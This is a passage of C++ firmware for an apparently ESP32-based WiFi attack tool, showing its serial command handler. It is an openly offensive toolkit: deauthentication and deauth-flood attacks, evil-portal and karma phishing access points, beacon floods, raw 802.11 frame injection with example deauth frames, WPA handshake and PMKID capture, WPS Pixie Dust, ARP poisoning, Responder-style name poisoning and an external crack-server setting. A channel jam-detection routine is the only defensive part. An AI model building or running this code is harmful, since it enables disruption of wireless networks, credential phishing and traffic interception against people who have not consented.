        out->println("jam <ch>  — beacon jam on channel");
        out->println("jamall  — jam all 2.4G channels");
        out->println("jamstop");
        out->println("");
        out->println("=== Evil / Phishing ===");
        out->println("evil <ssid>  — evil portal AP");
        out->println("evilstop");
        out->println("karma  — respond to all probe requests");
        out->println("karmastop");
        out->println("beacon <ch> [count] [prefix]  — fake beacon flood");
        out->println("beaconstop");
        out->println("framespam <hex> [rate_ms=0] [count=0]  — spam any raw 802.11 frame");
        out->println("framespamstop");
        out->println("");
        out->println("=== Network ===");
        out->println("netcut <target_ip> <gw_ip>  — ARP poison target");
        out->println("netcutstop");
        out->println("socks [port]  — start SOCKS4 proxy (default 1080)");
        out->println("socksstop");
        out->println("responder  — NBT-NS/LLMNR/MDNS poisoner");
        out->println("responderstop");
        out->println("");
        out->println("=== System ===");
        out->println("tasks      — list active tasks and their resources");
        out->println("stopall    — stop all running tasks");
        out->println("selftest   — run smoke tests");
        out->println("macro set <cmds>  — save startup macro (\\n between commands)");
        out->println("macro show|run|clear");
        out->println("txpower <dBm>  — set TX power");
        out->println("pmftest  — test PMF/802.11w detection");
        out->println("ping  — check C5 alive");
        out->println("reset  — reboot C5");
    }
    else if (line=="scan") {
        out->println("Scanning 2.4G + 5G...");
        esp_wifi_set_promiscuous(false);
        WiFi.mode(WIFI_STA);
        delay(100);

        // Scan 2.4G
        esp_wifi_set_band(WIFI_BAND_2G);
        delay(50);
        int n24 = WiFi.scanNetworks(false, true);
        if (n24 < 0) n24 = 0;

        // Collect 2.4G results before switching band
        struct ScanAP {
            char     ssid[33];
            uint8_t  bssid[6];
            int8_t   rssi;
            uint8_t  ch;
            uint8_t  enc;
        };
        ScanAP aps[64];
        int total = 0;
        for (int i = 0; i < n24 && total < 64; i++) {
            uint8_t *b = WiFi.BSSID(i);
            if (!b) continue;
            strncpy(aps[total].ssid, WiFi.SSID(i).c_str(), 32); aps[total].ssid[32]=0;
            memcpy(aps[total].bssid, b, 6);
            aps[total].rssi = WiFi.RSSI(i);
            aps[total].ch   = WiFi.channel(i);
            aps[total].enc  = (uint8_t)WiFi.encryptionType(i);
            total++;
        }
        WiFi.scanDelete();

        // Scan 5G
        esp_wifi_set_band(WIFI_BAND_5G);
        delay(50);
        int n5 = WiFi.scanNetworks(false, true);
        if (n5 < 0) n5 = 0;
        for (int i = 0; i < n5 && total < 64; i++) {
            uint8_t *b = WiFi.BSSID(i);
            if (!b) continue;
            strncpy(aps[total].ssid, WiFi.SSID(i).c_str(), 32); aps[total].ssid[32]=0;
            memcpy(aps[total].bssid, b, 6);
            aps[total].rssi = WiFi.RSSI(i);
            aps[total].ch   = WiFi.channel(i);
            aps[total].enc  = (uint8_t)WiFi.encryptionType(i);
            total++;
        }
        WiFi.scanDelete();
        esp_wifi_set_band(WIFI_BAND_2G);  // restore default

        if (total == 0) { out->println("None"); return; }

        for (int i = 0; i < total; i++) {
            uint8_t *b = aps[i].bssid;
            const char *enc;
            switch ((wifi_auth_mode_t)aps[i].enc) {
                case WIFI_AUTH_OPEN:          enc="OPEN"; break;
                case WIFI_AUTH_WEP:           enc="WEP"; break;
                case WIFI_AUTH_WPA_PSK:       enc="WPA1"; break;
                case WIFI_AUTH_WPA2_PSK:      enc="WPA2"; break;
                case WIFI_AUTH_WPA_WPA2_PSK:  enc="WPA1/2"; break;
                case WIFI_AUTH_WPA3_PSK:      enc="WPA3"; break;
                case WIFI_AUTH_WPA2_WPA3_PSK: enc="WPA2/3"; break;
                default:                      enc="ENC"; break;
            }
            char buf[160];
            snprintf(buf, sizeof(buf), "[%2d] %-28s %02X:%02X:%02X:%02X:%02X:%02X RSSI: %4d Ch: %3d %s %s",
                i+1, aps[i].ssid,
                b[0],b[1],b[2],b[3],b[4],b[5],
                aps[i].rssi, aps[i].ch,
                aps[i].ch > 14 ? "5GHz" : "2.4G", enc);
            out->println(buf);
        }
    }
    else if (line.startsWith("connect ")) {
        String r=line.substring(8); int sp=r.indexOf(' ');
        String first = sp<0 ? r : r.substring(0, sp);
        String rest  = sp<0 ? "" : r.substring(sp+1);

        uint8_t buf[7+32+1+64+1]; uint8_t idx=0;
        uint8_t bssid[6] = {0};
        uint8_t channel = 0;
        String ssid, pass;

        // Detect BSSID format: XX:XX:XX:XX:XX:XX (17 chars with colons)
        bool isBssid = (first.length() == 17 && first[2]==':' && first[5]==':');
        if (isBssid) {
            // parse BSSID
            int bi=0;
            for(int i=0;i<6&&bi<(int)first.length();i++){
                bssid[i]=(uint8_t)strtoul(first.substring(bi,bi+2).c_str(),nullptr,16);
                bi+=2; if(bi<(int)first.length()&&first[bi]==':') bi++;
            }
            // next token: channel or ssid
            int sp2 = rest.indexOf(' ');
            String next = sp2<0 ? rest : rest.substring(0,sp2);
            bool isNum = true;
            for(int i=0;i<(int)next.length();i++) if(!isdigit(next[i])){isNum=false;break;}
            if(isNum && next.length()>0) {
                channel = (uint8_t)next.toInt();
                rest = sp2<0 ? "" : rest.substring(sp2+1);
                sp2 = rest.indexOf(' ');
                ssid = sp2<0 ? rest : rest.substring(0,sp2);
                pass = sp2<0 ? "" : rest.substring(sp2+1);
            } else {
                ssid = next;
                pass = sp2<0 ? "" : rest.substring(sp2+1);
            }
        } else {
            ssid = first;
            pass = rest;
        }

        // Build new protocol payload: [bssid 6B][ch 1B][ssid_len][ssid][pass_len][pass]
        memcpy(buf+idx, bssid, 6); idx+=6;
        buf[idx++] = channel;
        uint8_t sl=(uint8_t)ssid.length(), pl=(uint8_t)pass.length();
        buf[idx++]=sl; memcpy(buf+idx,ssid.c_str(),sl); idx+=sl;
        buf[idx++]=pl; if(pl>0){memcpy(buf+idx,pass.c_str(),pl); idx+=pl;}
        out->println("Connecting...");
        handleWifiConnect(buf, idx);
        out->println(wifiConnected ? "OK: "+WiFi.localIP().toString() : "Failed");
    }
    else if (line=="disconnect")   { WiFi.disconnect(true); wifiConnected=false; out->println("Done"); }
    else if (line=="connect")      { out->println("Usage: connect <ssid> [pass]"); }
    else if (line=="ip")           { out->println(wifiConnected?WiFi.localIP().toString():"Not connected"); }
    else if (line.startsWith("ap ")) {
        String r=line.substring(3); int sp=r.indexOf(' ');
        String ssid=sp<0?r:r.substring(0,sp), pass=sp<0?"":r.substring(sp+1);
        WiFi.softAP(ssid.c_str(),pass.length()>0?pass.c_str():nullptr);
        apActive=true; out->println("AP: "+WiFi.softAPIP().toString());
    }
    else if (line=="apstop")       { WiFi.softAPdisconnect(true); apActive=false; out->println("Done"); }
    else if (line=="status")       {
        char buf[256];
        snprintf(buf, sizeof(buf), "WiFi:%s AP:%s Sniff:%s Deauth:%s Evil:%s Karma:%s Netcut:%s Socks:%s Resp:%s",
            wifiConnected?"ON":"OFF",apActive?"ON":"OFF",sniffActive?"ON":"OFF",
            deauthActive?"ON":"OFF",evilActive?"ON":"OFF",karmaActive?"ON":"OFF",
            netcutActive?"ON":"OFF",socksActive?"ON":"OFF",responderActive?"ON":"OFF");
        out->println(buf);
        if(wifiConnected) {
            snprintf(buf, sizeof(buf), "SSID:%s RSSI:%d Ch:%d IP:%s",
                WiFi.SSID().c_str(),WiFi.RSSI(),WiFi.channel(),WiFi.localIP().toString().c_str());
            out->println(buf);
        }
    }
    else if (line.startsWith("clients ")) {
        // clients <bssid> <channel> [seconds]
        // Passive sniff — collect MACs of clients associated with target AP
        String r = line.substring(8);
        // parse BSSID (first token)
        int sp1 = r.indexOf(' ');
        if (sp1 < 0) { out->println("Usage: clients <bssid> <channel> [seconds=15]"); return; }
        String macStr = r.substring(0, sp1);
        String rest   = r.substring(sp1 + 1);
        int sp2 = rest.indexOf(' ');
        uint8_t ch       = (uint8_t)(sp2 < 0 ? rest : rest.substring(0, sp2)).toInt();
        uint16_t durSec  = sp2 < 0 ? 15 : (uint16_t)rest.substring(sp2 + 1).toInt();
        if (durSec < 5)  durSec = 5;
        if (durSec > 60) durSec = 60;

        // Parse target BSSID
        uint8_t tgt[6] = {0};
        { int idx = 0;
          for (int i = 0; i < 6 && idx < (int)macStr.length(); i++) {
              tgt[i] = (uint8_t)strtoul(macStr.substring(idx, idx+2).c_str(), nullptr, 16);
              idx += 2; if (idx < (int)macStr.length() && macStr[idx] == ':') idx++;
          }
        }

        char tbuf[32];
        snprintf(tbuf, sizeof(tbuf), "Sniffing ch%d for %ds...", ch, durSec);
        out->println(tbuf);

        // Set channel
        if (ch <= 14) esp_wifi_set_band(WIFI_BAND_2G);
        else          esp_wifi_set_band(WIFI_BAND_5G);
        delay(50);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

        // Client table: up to 32 unique MACs + frame counts
        static uint8_t  _clMac[32][6];
        static uint16_t _clCnt[32];
        static uint8_t  _clN;
        static uint8_t  _clTgt[6];

        memcpy(_clTgt, tgt, 6);
        _clN = 0;
        memset(_clMac, 0, sizeof(_clMac));
        memset(_clCnt, 0, sizeof(_clCnt));

        // Promiscuous callback — runs in WiFi task context
        esp_wifi_set_promiscuous_rx_cb([](void *buf, wifi_promiscuous_pkt_type_t type) {
            wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t*)buf;
            const uint8_t *d = pkt->payload;
            uint16_t plen    = pkt->rx_ctrl.sig_len;
            if (plen < 24) return;

            // Frame control: skip beacon/probe-resp from the AP itself (type=mgmt subtype=0x08/0x05)
            uint8_t ftype = (d[0] >> 2) & 0x03; // 0=mgmt 2=data
            uint8_t fsub  = (d[0] >> 4) & 0x0F;

            // addr1=RA, addr2=TA(source), addr3=BSSID for data/mgmt to-DS
            // For frames FROM a client TO the AP: ToDS=1, addr1=BSSID, addr2=client, addr3=BSSID
            // For frames FROM the AP TO a client: FromDS=1, addr1=client, addr2=BSSID, addr3=BSSID
            // We want addr2 when addr3 matches target BSSID and addr2 != BSSID
            const uint8_t *addr2 = d + 10;
            const uint8_t *addr3 = d + 16;

            // Check addr3 == target BSSID
            if (memcmp(addr3, _clTgt, 6) != 0) return;
            // Skip if addr2 == target BSSID (AP → client, addr2 is AP)
            if (memcmp(addr2, _clTgt, 6) == 0) return;
            // Skip multicast/broadcast source
            if (addr2[0] & 0x01) return;

            // Find or insert
            for (uint8_t i = 0; i < _clN; i++) {
                if (memcmp(_clMac[i], addr2, 6) == 0) { _clCnt[i]++; return; }
            }
            if (_clN < 32) {
                memcpy(_clMac[_clN], addr2, 6);
                _clCnt[_clN] = 1;
                _clN++;
            }
        });

        wifi_promiscuous_filter_t flt = {.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL};
        esp_wifi_set_promiscuous_filter(&flt);
        esp_wifi_set_promiscuous(true);

        // Wait durSec, print progress every 5s
        unsigned long end = millis() + (unsigned long)durSec * 1000UL;
        uint16_t remaining = durSec;
        while (millis() < end) {
            delay(5000);
            remaining = (uint16_t)((end - millis()) / 1000UL);
            char pb[32];
            snprintf(pb, sizeof(pb), "  [%ds left, %d found]", remaining, _clN);
            out->println(pb);
            if (millis() >= end) break;
        }

        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(nullptr);

        // Print results
        if (_clN == 0) {
            out->println("No clients detected.");
        } else {
            char hdr[64];
            snprintf(hdr, sizeof(hdr), "--- %d client(s) on BSSID %02X:%02X:%02X:%02X:%02X:%02X ---",
                _clN, tgt[0],tgt[1],tgt[2],tgt[3],tgt[4],tgt[5]);
            out->println(hdr);
            for (uint8_t i = 0; i < _clN; i++) {
                char row[48];
                snprintf(row, sizeof(row), "  [%2d] %02X:%02X:%02X:%02X:%02X:%02X  frames:%d",
                    i+1,
                    _clMac[i][0],_clMac[i][1],_clMac[i][2],
                    _clMac[i][3],_clMac[i][4],_clMac[i][5],
                    _clCnt[i]);
                out->println(row);
            }
        }
    }
    else if (line.startsWith("sniff ")) {
        String r = line.substring(6);
        int sp = r.indexOf(' ');
        uint8_t ch     = (uint8_t)(sp<0 ? r : r.substring(0,sp)).toInt();
        uint8_t filter = sp<0 ? 0 : (uint8_t)r.substring(sp+1).toInt();
        uint8_t p[2] = {ch, filter};
        handleSniffStart(p, 2);
        char buf[32]; snprintf(buf, sizeof(buf), "Sniffing ch=%d filter=%d", ch, filter);
        out->println(buf);
    }
    else if (line=="sniff")        { out->println("Usage: sniff <channel>"); }
    else if (line=="sniffstop")    { handleSniffStop(); out->println("Done"); }
    else if (line.startsWith("ch ")){
        uint8_t ch=line.substring(3).toInt();
        if (ch <= 14) esp_wifi_set_band(WIFI_BAND_2G);
        else          esp_wifi_set_band(WIFI_BAND_5G);
        delay(50);
        esp_wifi_set_channel(ch,WIFI_SECOND_CHAN_NONE);
        char buf[32]; snprintf(buf,sizeof(buf),"Ch %d (%s)", ch, ch<=14?"2.4G":"5G");
        out->println(buf);
    }
    else if (line.startsWith("evil ")) {
        String ssid=line.substring(5); if(ssid.length()>32)ssid=ssid.substring(0,32);
        uint8_t p[33]; p[0]=(uint8_t)ssid.length(); memcpy(p+1,ssid.c_str(),ssid.length());
        handleEvilPortalStart(p,1+ssid.length()); out->println("Evil portal started");
    }
    else if (line=="evilstop")     { handleEvilPortalStop(); out->println("Done"); }
    else if (line=="karma")        { handleKarmaStart(); out->println("Karma started"); }
    else if (line=="karmastop")    { handleKarmaStop(); out->println("Done"); }
    else if (line.startsWith("deauth ")) {
        auto parseMac = [](const String &s, uint8_t *mac) {
            int idx=0;
            for(int i=0;i<6&&idx<(int)s.length();i++){
                mac[i]=(uint8_t)strtoul(s.substring(idx,idx+2).c_str(),nullptr,16);
                idx+=2; if(idx<(int)s.length()&&s[idx]==':') idx++;
            }
        };
        auto isNumber = [](const String &s) {
            for(int i=0;i<(int)s.length();i++) if(!isdigit(s[i])) return false;
            return s.length()>0;
        };
        String r = line.substring(7);
        uint8_t bssid[6]={0}, client[6]={0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        uint8_t ch = 0;
        int sp1 = r.indexOf(' ');
        parseMac(sp1<0 ? r : r.substring(0,sp1), bssid);
        if (sp1 > 0) {
            String rest = r.substring(sp1+1);
            int sp2 = rest.indexOf(' ');
            String arg2 = sp2<0 ? rest : rest.substring(0,sp2);
            if (isNumber(arg2)) ch = (uint8_t)arg2.toInt();
            else { parseMac(arg2, client); if (sp2 > 0) ch = (uint8_t)rest.substring(sp2+1).toInt(); }
        }
        uint8_t p[14]; memcpy(p,bssid,6); memcpy(p+6,client,6); p[12]=7; p[13]=ch;
        handleDeauthStart(p,14);
        char buf[64]; snprintf(buf,sizeof(buf),"Deauth started BSSID=%02X:%02X:%02X:%02X:%02X:%02X ch=%d",
            bssid[0],bssid[1],bssid[2],bssid[3],bssid[4],bssid[5], ch);
        out->println(buf);
    }
    else if (line=="deauth")       { out->println("Usage: deauth <bssid> [channel]  OR  deauth <bssid> <client> <channel>"); }
    else if (line=="deauthstop")   { handleDeauthStop(); out->println("Done"); }
    else if (line.startsWith("deauthperf ") || line == "deauthperf") {
        // deauthperf [eco|normal|redline]
        String arg = line.length() > 11 ? line.substring(11) : "";
        arg.trim();
        if (arg == "eco")           { s_deauthPerfMode = DEAUTH_ECO;     out->println("[deauthperf] eco — low fps, cool"); }
        else if (arg == "normal")   { s_deauthPerfMode = DEAUTH_NORMAL;  out->println("[deauthperf] normal — balanced"); }
        else if (arg == "redline")  {
            s_deauthPerfMode = DEAUTH_REDLINE;
            out->println("[deauthperf] *** REDLINE MODE ***");
            out->println("  Maximum TX rate — no inter-frame delay.");
            out->println("  WARNING: chip runs very hot. Thermal throttle kicks in at 80C.");
            out->println("  Sustained use without airflow may permanently damage the chip.");
        }
        else {
            const char *names[] = {"eco", "normal", "redline"};
            char buf[72]; snprintf(buf, sizeof(buf), "[deauthperf] current=%s  usage: deauthperf [eco|normal|redline]",
                names[s_deauthPerfMode]);
            out->println(buf);
        }
    }
    else if (line=="deauthfloodstop") { handleDeauthFloodStop(); out->println("Done"); }
    else if (line.startsWith("deauthflood")) {
        // deauthflood [2.4G|5G|all]
        String arg = line.length() > 12 ? line.substring(12) : "all";
        uint8_t band = 2;
        if (arg == "2.4G" || arg == "2.4g") band = 0;
        else if (arg == "5G" || arg == "5g") band = 1;
        uint8_t p[2] = {0x00, band};
        handleDeauthFloodStart(p, 2);
        char buf[32]; snprintf(buf, sizeof(buf), "Flood started band=%s",
            band==0?"2.4G":band==1?"5G":"all"); out->println(buf);
    }
    else if (line.startsWith("beacon ")) {
        // beacon <ch> [count=0] [prefix]
        String r = line.substring(7);
        int sp1 = r.indexOf(' ');
        uint8_t ch = (uint8_t)(sp1 < 0 ? r : r.substring(0, sp1)).toInt();
        uint16_t count = 0;
        String prefix = "";
        if (sp1 > 0) {
            String rest = r.substring(sp1 + 1);
            int sp2 = rest.indexOf(' ');
            count = (uint16_t)(sp2 < 0 ? rest : rest.substring(0, sp2)).toInt();
            if (sp2 > 0) prefix = rest.substring(sp2 + 1);
        }
        uint8_t p[4 + 28];
        p[0] = ch; p[1] = (count >> 8) & 0xFF; p[2] = count & 0xFF;
        uint8_t plen = (uint8_t)prefix.length();
        if (plen > 28) plen = 28;
        p[3] = plen;
        if (plen > 0) memcpy(p + 4, prefix.c_str(), plen);
        handleBeaconFloodStart(p, 4 + plen);
        char buf[48]; snprintf(buf, sizeof(buf), "Beacon flood ch=%d count=%d", ch, count);
        out->println(buf);
    }
    else if (line=="beaconstop")   { handleBeaconFloodStop(); out->println("Done"); }
    else if (line.startsWith("framespam ") || line == "framespam") {
        // framespam <hex> [rate_ms=0] [count=0]
        // hex = raw 802.11 frame bytes, e.g. "80000000ffffffff..."
        // rate_ms=0 means as fast as possible
        // count=0 means infinite until framespamstop
        //
        // Example — custom probe request:
        //   framespam 40000000ffffffffffff020000000000000000000000
        //
        // Example — custom deauth:
        //   framespam c0003a01ffffffffffff02aabbcc00001234567890ab00000700
        String r = line.length() > 10 ? line.substring(10) : "";
        r.trim();
        if (r.length() == 0) {
            out->println("Usage: framespam <hex_frame> [rate_ms=0] [count=0]");
            out->println("       framespamstop");
            out->println("Example: framespam 80000000ffffffffffff02aabbccddee00 0 100");
        } else {
            // Parse: hex [rate_ms] [count]
            int sp1 = r.indexOf(' ');
            String hexStr  = sp1 < 0 ? r : r.substring(0, sp1);
            String rest    = sp1 < 0 ? "" : r.substring(sp1 + 1);
            int sp2 = rest.indexOf(' ');
            uint32_t rateMs = sp2 < 0 ? rest.toInt() : rest.substring(0, sp2).toInt();
            uint32_t count  = sp2 < 0 ? 0 : rest.substring(sp2 + 1).toInt();

            // Decode hex string to bytes
            int hexLen = hexStr.length();
            if (hexLen < 2 || hexLen > 500 || (hexLen & 1)) {
                out->println("Error: hex must be 2-500 chars, even length");
            } else {
                uint8_t frameBuf[250];
                int frameLen = hexLen / 2;
                for (int i = 0; i < frameLen; i++) {
                    char h[3] = { hexStr[i*2], hexStr[i*2+1], 0 };
                    frameBuf[i] = (uint8_t)strtoul(h, nullptr, 16);
                }

                // Stop previous if running
                if (s_fsTask) { s_fsStop = true; unsigned long t=millis(); while(s_fsTask&&millis()-t<1000)delay(10); }

                // Copy frame to global buffer
                memcpy(s_fsFrame, frameBuf, frameLen);
                s_fsFrameLen = frameLen;
                s_fsRateMs   = rateMs;
                s_fsCount    = count;
                s_fsStop     = false;

                if (!taskCreate(fsTaskFn, "framespam", 3072, nullptr, 4, &s_fsTask)) return;
                taskRegAdd("framespam", &s_fsTask, &s_fsStop, RES_TX_INJECT);
                char buf[64];
                snprintf(buf, sizeof(buf), "Spamming %d-byte frame @ %lums rate, count=%lu",
                    frameLen, (unsigned long)rateMs, (unsigned long)count);
                out->println(buf);
            }
        }
    }
    else if (line=="framespamstop") {
        s_fsStop = true;
        unsigned long t = millis(); while(s_fsTask && millis()-t < 1000) delay(10);
        out->println("Done.");
    }
    else if (line.startsWith("handshake ")) {
        // handshake <bssid> <channel> [seconds=30]
        // handshake <bssid> all [seconds=60]   ← hop all channels
        String r = line.substring(10);
        int sp1 = r.indexOf(' ');
        if (sp1 < 0) { out->println("Usage: handshake <bssid> <ch|all> [sec=30]"); }
        else {
            String macStr = r.substring(0, sp1);
            String rest   = r.substring(sp1+1);
            int sp2 = rest.indexOf(' ');
            String chStr = sp2<0 ? rest : rest.substring(0,sp2);
            uint8_t ch  = (chStr == "all" || chStr == "0") ? 0 : (uint8_t)chStr.toInt();
            uint8_t sec = sp2<0 ? (ch==0?60:30) : (uint8_t)rest.substring(sp2+1).toInt();
            uint8_t bssid[6] = {0};
            { int idx=0;
              for(int i=0;i<6&&idx<(int)macStr.length();i++){
                  bssid[i]=(uint8_t)strtoul(macStr.substring(idx,idx+2).c_str(),nullptr,16);
                  idx+=2; if(idx<(int)macStr.length()&&macStr[idx]==':') idx++;
              }
            }
            uint8_t p[8]; memcpy(p,bssid,6); p[6]=ch; p[7]=sec;
            handleHandshakeStart(p, 8);
            char buf[64];
            if (ch == 0)
                snprintf(buf,sizeof(buf),"Handshake capture ALL channels sec=%d", sec);
            else
                snprintf(buf,sizeof(buf),"Handshake capture started ch=%d sec=%d", ch, sec);
            out->println(buf);
        }
    }
    else if (line=="handshakestop") { handleHandshakeStop(); out->println("Done"); }
    else if (line.startsWith("pmkid ") || line == "pmkid") {
        // pmkid <bssid> <ch> [ssid]
        if (line == "pmkid") { out->println("Usage: pmkid <bssid> <ch> [ssid]"); }
        else {
            String r = line.substring(6);
            int sp1 = r.indexOf(' ');
            if (sp1 < 0) { out->println("Usage: pmkid <bssid> <ch> [ssid]"); }
            else {
                String macStr = r.substring(0, sp1);
                String rest   = r.substring(sp1+1);
                int sp2 = rest.indexOf(' ');
                uint8_t ch  = (uint8_t)(sp2<0 ? rest : rest.substring(0,sp2)).toInt();
                String ssid = sp2<0 ? "" : rest.substring(sp2+1);
                uint8_t bssid[6]={0};
                { int idx=0;
                  for(int i=0;i<6&&idx<(int)macStr.length();i++){
                      bssid[i]=(uint8_t)strtoul(macStr.substring(idx,idx+2).c_str(),nullptr,16);
                      idx+=2; if(idx<(int)macStr.length()&&macStr[idx]==':') idx++;
                  }
                }
                uint8_t sl = (uint8_t)ssid.length();
                uint8_t buf[7+32]; uint8_t idx=0;
                memcpy(buf+idx, bssid, 6); idx+=6;
                buf[idx++]=ch; buf[idx++]=sl;
                if(sl>0) { memcpy(buf+idx,ssid.c_str(),sl); idx+=sl; }
                handlePmkidAttack(buf, idx);
                char msgbuf[48]; snprintf(msgbuf,sizeof(msgbuf),"PMKID attack ch=%d", ch);
                out->println(msgbuf);
            }
        }
    }
    else if (line == "pmkidstop") { handlePmkidStop(); out->println("Done"); }
    else if (line=="handshake")    { out->println("Usage: handshake <bssid> <ch> [sec=30]"); }
    else if (line.startsWith("apfinger ") || line == "apfinger") {
        // apfinger <channel> [seconds=15]
        if (line == "apfinger") { out->println("Usage: apfinger <ch> [sec=15]"); }
        else {
            String r = line.substring(9);
            int sp = r.indexOf(' ');
            uint8_t ch  = (uint8_t)(sp<0 ? r : r.substring(0,sp)).toInt();
            uint8_t sec = sp<0 ? 15 : (uint8_t)r.substring(sp+1).toInt();
            uint8_t p[2] = {ch, sec};
            handleApFinger(p, 2);
            char buf[48]; snprintf(buf,sizeof(buf),"AP fingerprint ch=%d sec=%d", ch, sec);
            out->println(buf);
        }
    }
    else if (line.startsWith("chscan") || line == "chscan") {
        // chscan [seconds=30]
        uint8_t sec = line.length() > 7 ? (uint8_t)line.substring(7).toInt() : 30;
        handleChScan(&sec, 1);
        char buf[32]; snprintf(buf,sizeof(buf),"Channel scan %ds", sec); out->println(buf);
    }
    else if (line == "fpstop") { handleFpStop(); out->println("Done"); }
    else if (line.startsWith("probe ") || line == "probe") {
        // probe [channel]  — start probe sniffer on channel (0=current)
        uint8_t ch = line.length() > 6 ? (uint8_t)line.substring(6).toInt() : 0;
        handleProbeSniffStart(&ch, 1);
        char buf[32]; snprintf(buf, sizeof(buf), "Probe sniffer ch=%d", ch);
        out->println(buf);
    }
    else if (line == "probestop") { handleProbeSniffStop(); out->println("Done"); }
    else if (line.startsWith("wpspixie ") || line == "wpspixie") {
        // wpspixie <bssid> <channel>
        if (line == "wpspixie") { out->println("Usage: wpspixie <bssid> <ch>"); }
        else {
            String r = line.substring(9);
            int sp = r.indexOf(' ');
            if (sp < 0) { out->println("Usage: wpspixie <bssid> <ch>"); }
            else {
                String macStr = r.substring(0, sp);
                uint8_t ch = (uint8_t)r.substring(sp+1).toInt();
                uint8_t bssid[6] = {0};
                { int idx=0;
                  for(int i=0;i<6&&idx<(int)macStr.length();i++){
                      bssid[i]=(uint8_t)strtoul(macStr.substring(idx,idx+2).c_str(),nullptr,16);
                      idx+=2; if(idx<(int)macStr.length()&&macStr[idx]==':') idx++;
                  }
                }
                uint8_t p[7]; memcpy(p,bssid,6); p[6]=ch;
                handleWpsPixieStart(p, 7);
                char buf[64];
                snprintf(buf,sizeof(buf),"WPS Pixie Dust started ch=%d", ch);
                out->println(buf);
            }
        }
    }
    else if (line == "wpsstop") { handleWpsPixieStop(); out->println("Done"); }
    else if (line.startsWith("crackserver ")) {
        // crackserver <host:port>  — set crack server URL
        String url = line.substring(12);
        url.trim();
        strncpy(s_crackServerUrl, url.c_str(), sizeof(s_crackServerUrl)-1);
        s_crackServerUrl[sizeof(s_crackServerUrl)-1] = 0;
        char buf[80]; snprintf(buf, sizeof(buf), "Crack server: %s", s_crackServerUrl);
        out->println(buf);
    }
    else if (line == "crackserver") {
        out->println(s_crackServerUrl[0] ? s_crackServerUrl : "(not set)");
        out->println("Usage: crackserver <host:port>");
    }
    else if (line.startsWith("netcut ")) {
        String r=line.substring(7); int sp=r.indexOf(' ');
        if(sp<0){out->println("Usage: netcut <target_ip> <gw_ip>");return;}
        IPAddress t,g; t.fromString(r.substring(0,sp)); g.fromString(r.substring(sp+1));
        uint8_t p[8]={(uint8_t)t[0],(uint8_t)t[1],(uint8_t)t[2],(uint8_t)t[3],
                      (uint8_t)g[0],(uint8_t)g[1],(uint8_t)g[2],(uint8_t)g[3]};
        handleNetcutStart(p,8); out->println("Netcut started");
    }
    else if (line=="netcutstop")   { handleNetcutStop(); out->println("Done"); }
    else if (line=="socksstop")    { handleSocksStop(); out->println("Done"); }
    else if (line.startsWith("socks")) {
        uint16_t port=line.length()>5?line.substring(6).toInt():1080;
        uint8_t p[2]={(uint8_t)(port>>8),(uint8_t)port};
        handleSocksStart(p,2);
        char buf[20]; snprintf(buf,sizeof(buf),"SOCKS4 :%d",port); out->println(buf);
    }
    else if (line=="responder")    { handleResponderStart(nullptr,0); out->println("Responder started"); }
    else if (line=="responderstop"){ handleResponderStop(); out->println("Done"); }
    else if (line.startsWith("jam ")) {
        uint8_t ch = (uint8_t)line.substring(4).toInt();
        if (ch == 0) ch = 1;
        handleJamDetectStart(&ch, 1);
        char buf[32]; snprintf(buf,sizeof(buf),"Jam detect started ch=%d", ch); out->println(buf);
    }
    else if (line=="jamall") {
        // Scan all channels, 500ms each, report any with deauths > threshold
        static const uint8_t channels[] = {
            1,2,3,4,5,6,7,8,9,10,11,12,13,  // 2.4GHz
            36,40,44,48,52,56,60,64,          // 5GHz UNII-1/2
            100,104,108,112,116,120,124,128,132,136,140,144, // 5GHz UNII-2e
            149,153,157,161,165               // 5GHz UNII-3
        };
        const int nCh = sizeof(channels);

        out->println("Scanning all channels (500ms each)...");
        esp_wifi_set_promiscuous(false);
        WiFi.mode(WIFI_STA);
        delay(50);

        wifi_promiscuous_filter_t f = {.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT};
        esp_wifi_set_promiscuous_filter(&f);
        esp_wifi_set_promiscuous_rx_cb(jamPromiscCb);

        jamActive = true;
        bool found = false;
        for (int i = 0; i < nCh; i++) {
            uint8_t ch = channels[i];
            if (ch > 14) esp_wifi_set_band(WIFI_BAND_5G);
            else         esp_wifi_set_band(WIFI_BAND_2G);
            delay(10);
            esp_wifi_set_promiscuous(true);
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            s_jamDeauthCnt = 0; s_jamBeaconCnt = 0;
            delay(500);
            uint32_t d = s_jamDeauthCnt, b = s_jamBeaconCnt;
            esp_wifi_set_promiscuous(false);

            uint8_t lv = 0;
            if      (d > 100) lv = 3;
            else if (d > 30)  lv = 2;
            else if (d > 10)  lv = 1;
            if (b > 200 && lv < 2) lv = 2;

            if (lv > 0) {
                char row[48];
                snprintf(row, sizeof(row), "  ch%3d: deauths=%lu beacons=%lu [L%d]",
                    ch, (unsigned long)d, (unsigned long)b, lv);
                out->println(row);
                found = true;
            }
        }
        jamActive = false;
        esp_wifi_set_band(WIFI_BAND_2G); // restore to 2.4G
        if (!found) out->println("No jamming detected.");
        else        out->println("Done.");
    }
    else if (line.startsWith("radar ")) {
        // radar <bssid> — continuous distance estimation every 5s, radarstop to cancel
        String r = line.substring(6);
        int sp = r.indexOf(' ');
        String macStr = sp < 0 ? r : r.substring(0, sp);

        uint8_t tgt[6] = {0};
        { int idx = 0;
          for (int i = 0; i < 6 && idx < (int)macStr.length(); i++) {
              tgt[i] = (uint8_t)strtoul(macStr.substring(idx, idx+2).c_str(), nullptr, 16);
              idx += 2; if (idx < (int)macStr.length() && macStr[idx] == ':') idx++;
          }
        }

        // Stop any running radar first
        if (s_radarTask) { s_radarStop = true; unsigned long t=millis(); while(s_radarTask&&millis()-t<1000) delay(10); }
        memcpy(s_radarBssid, tgt, 6);
        s_radarStop = false;
        xTaskCreate(radarTaskFn, "radar", 4096, nullptr, 3, &s_radarTask);
        taskRegAdd("radar", &s_radarTask, &s_radarStop, RES_WIFI_SCAN);
        char hdr[48];
        snprintf(hdr, sizeof(hdr), "Radar: %02X:%02X:%02X:%02X:%02X:%02X (continuous)",
            tgt[0],tgt[1],tgt[2],tgt[3],tgt[4],tgt[5]);
        out->println(hdr);
    }
    else if (line=="radarstop") {
        s_radarStop = true;
        unsigned long t = millis();
